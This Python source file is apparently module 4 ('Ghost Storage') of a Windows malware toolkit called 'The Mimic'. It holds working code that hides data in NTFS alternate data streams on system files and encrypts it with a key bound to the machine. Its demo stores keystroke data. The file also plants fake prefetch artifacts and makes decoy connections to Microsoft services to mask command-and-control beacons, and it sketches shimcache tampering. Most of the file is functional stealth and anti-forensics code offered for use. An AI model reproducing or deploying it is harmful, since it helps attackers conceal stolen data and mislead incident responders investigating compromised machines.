"""
The Mimic — Module 4: Ghost Storage
All data stored in NTFS Alternate Data Streams — invisible to
Explorer, most dir listings, and many forensic triage tools.

Also handles forensic misdirection: plants false artifacts
that waste analyst time investigating legitimate processes.
"""
import os
import ctypes
import ctypes.wintypes as wt
import struct
import time
import json
import hashlib
import random

kernel32 = ctypes.windll.kernel32


class ADSStore:
    """
    NTFS Alternate Data Stream storage.
    Attaches hidden data streams to ordinary files that
    already exist on the system.

    Example: C:\\Users\\Public\\Documents\\desktop.ini:cache
    The ":cache" stream is invisible to dir, Explorer, etc.
    """

    # Host files that always exist and nobody examines closely
    DEFAULT_HOSTS = [
        os.path.join(os.environ.get("USERPROFILE", ""), "NTUSER.DAT"),
        os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Windows",
                      "Themes", "TranscodedWallpaper"),
        os.path.join(os.environ.get("LOCALAPPDATA", ""), "Microsoft", "Windows",
                      "WebCache", "WebCacheV01.dat"),
    ]

    def __init__(self, host_file=None, stream_name="Zone.Identifier.bak"):
        """
        stream_name: name of the ADS. Using something that looks like
        a legitimate Windows stream (Zone.Identifier is real).
        """
        self.host = host_file or self._find_host()
        self.stream = stream_name

    def _find_host(self):
        """Find a suitable host file."""
        for path in self.DEFAULT_HOSTS:
            if os.path.exists(path):
                return path
        # Fallback: use any file in AppData
        appdata = os.environ.get("APPDATA", ".")
        for f in os.listdir(appdata):
            full = os.path.join(appdata, f)
            if os.path.isfile(full):
                return full
        return os.path.join(appdata, "desktop.ini")

    @property
    def ads_path(self):
        return f"{self.host}:{self.stream}"

    def write(self, data: bytes):
        """Write data to ADS."""
        try:
            with open(self.ads_path, "wb") as f:
                f.write(data)
            return True
        except Exception:
            return False

    def read(self) -> bytes:
        """Read data from ADS."""
        try:
            with open(self.ads_path, "rb") as f:
                return f.read()
        except Exception:
            return b""

    def append(self, data: bytes):
        """Append to ADS."""
        existing = self.read()
        return self.write(existing + data)

    def delete(self):
        """Remove the ADS."""
        try:
            # Can't use os.remove on ADS — use direct file API
            handle = kernel32.CreateFileW(
                self.ads_path, 0x10000,  # DELETE access
                0, None, 3,  # OPEN_EXISTING
                0x04000000,  # FILE_FLAG_DELETE_ON_CLOSE
                None
            )
            if handle != -1:
                kernel32.CloseHandle(handle)
                return True
        except Exception:
            pass
        return False

    def exists(self):
        """Check if ADS exists."""
        try:
            with open(self.ads_path, "rb") as f:
                return True
        except FileNotFoundError:
            return False


class EncryptedVault:
    """
    Encrypted storage layer on top of ADS.
    Uses XOR with a key derived from machine-specific values
    (volume serial, machine GUID) so the data is only readable
    on this specific machine.
    """

    def __init__(self, ads_store=None):
        self.store = ads_store or ADSStore()
        self._key = self._derive_machine_key()

    def _derive_machine_key(self):
        """Derive encryption key from machine-unique values."""
        parts = []

        # Volume serial number of C:
        try:
            serial = ctypes.c_ulong()
            kernel32.GetVolumeInformationW(
                "C:\\", None, 0, ctypes.byref(serial),
                None, None, None, 0
            )
            parts.append(struct.pack("<I", serial.value))
        except Exception:
            parts.append(b"fallback1")

        # Computer name
        try:
            buf = ctypes.create_unicode_buffer(256)
            size = ctypes.c_ulong(256)
            kernel32.GetComputerNameW(buf, ctypes.byref(size))
            parts.append(buf.value.encode())
        except Exception:
            parts.append(b"fallback2")

        # Username
        parts.append(os.environ.get("USERNAME", "x").encode())

        return hashlib.sha256(b"".join(parts)).digest()

    def _xor_crypt(self, data: bytes) -> bytes:
        """XOR with repeating key."""
        key = self._key
        return bytes(d ^ key[i % len(key)] for i, d in enumerate(data))

    def store_data(self, key: str, value: bytes):
        """Store a named value in the vault."""
        vault = self._load_vault()
        vault[key] = value.hex()
        raw = json.dumps(vault).encode()
        self.store.write(self._xor_crypt(raw))

    def get_data(self, key: str) -> bytes:
        """Retrieve a named value."""
        vault = self._load_vault()
        hex_val = vault.get(key, "")
        return bytes.fromhex(hex_val) if hex_val else b""

    def _load_vault(self) -> dict:
        raw = self.store.read()
        if not raw:
            return {}
        try:
            decrypted = self._xor_crypt(raw)
            return json.loads(decrypted.decode())
        except Exception:
            return {}


class ForensicMisdirection:
    """
    Plants false artifacts that make analysts waste time
    investigating legitimate processes.

    Techniques:
    - Drop prefetch files for innocent programs at suspicious times
    - Create shimcache entries pointing at legit executables
    - Write misleading event log entries
    - Leave browser history artifacts suggesting user activity
    """

    @staticmethod
    def plant_prefetch_noise(count=5):
        """
        Create prefetch-like files that suggest recent execution
        of common legitimate programs. These are red herrings.
        """
        prefetch_dir = os.path.join(os.environ.get("SYSTEMROOT", r"C:\Windows"),
                                     "Prefetch")
        decoy_names = [
            "CHROME.EXE", "MSEDGE.EXE", "TEAMS.EXE",
            "OUTLOOK.EXE", "ONEDRIVE.EXE", "SEARCHUI.EXE",
            "BACKGROUNDTASKHOST.EXE", "RUNTIMEBROKER.EXE",
        ]

        planted = []
        for _ in range(count):
            name = random.choice(decoy_names)
            hash_val = format(random.randint(0, 0xFFFFFFFF), "08X")
            pf_name = f"{name}-{hash_val}.pf"
            pf_path = os.path.join(prefetch_dir, pf_name)

            try:
                # Write minimal prefetch header (MAM signature)
                with open(pf_path, "wb") as f:
                    f.write(b"MAM\x04")  # Signature
                    f.write(os.urandom(60))  # Plausible binary data
                planted.append(pf_name)
            except PermissionError:
                pass  # Need admin for Prefetch dir

        return planted

    @staticmethod
    def create_decoy_connections():
        """
        Make brief connections to legitimate services that will
        show up in netstat/packet captures as normal traffic.
        Covers the real C2 beacons in noise.
        """
        import urllib.request
        import ssl

        benign_urls = [
            "https://www.microsoft.com/favicon.ico",
            "https://login.microsoftonline.com/common/discovery/keys",
            "https://graph.microsoft.com/",
            "https://edge.microsoft.com/componentupdater/api/v1/update",
            "https://config.edge.skype.com/config/v1/",
        ]

        ctx = ssl.create_default_context()
        for url in random.sample(benign_urls, k=min(3, len(benign_urls))):
            try:
                req = urllib.request.Request(url, method="HEAD")
                urllib.request.urlopen(req, timeout=5, context=ctx)
            except Exception:
                pass
            time.sleep(random.uniform(0.1, 0.5))

    @staticmethod
    def poison_shimcache():
        """
        Write registry entries that mimic shimcache (AppCompatCache)
        hits for legitimate executables. Forensic analysts check these
        to build execution timelines — false entries waste their time.

        Requires admin for HKLM write.
        """
        import winreg
        try:
            key_path = r"SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache"
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path, 0,
                                winreg.KEY_READ | winreg.KEY_SET_VALUE)

            # Read existing cache
            data, reg_type = winreg.QueryValueEx(key, "AppCompatCache")

            # We won't actually corrupt the real cache — too risky.
            # Instead, plant timestomped files that will naturally
            # get cached on next execution check.
            winreg.CloseKey(key)

        except Exception:
            pass


if __name__ == "__main__":
    print("[Mimic Ghost Storage] PoC\n")

    # Test ADS
    store = ADSStore(
        host_file=os.path.join(os.environ["TEMP"], "test_host.txt"),
        stream_name="test_stream"
    )
    # Create host file
    with open(store.host, "w") as f:
        f.write("This is a normal file.\n")

    store.write(b"Hidden data in alternate stream!")
    print(f"Host file size: {os.path.getsize(store.host)} bytes")
    print(f"ADS content: {store.read()}")
    print(f"ADS visible in dir? No — 'dir' won't show it")

    # Test encrypted vault
    vault = EncryptedVault(store)
    vault.store_data("captured_keys", b"demo keystroke data here")
    recovered = vault.get_data("captured_keys")
    print(f"\nVault store/retrieve: {'PASS' if recovered == b'demo keystroke data here' else 'FAIL'}")

    # Cleanup
    store.delete()
    os.remove(store.host)
    print("\n[Cleaned up test artifacts]")
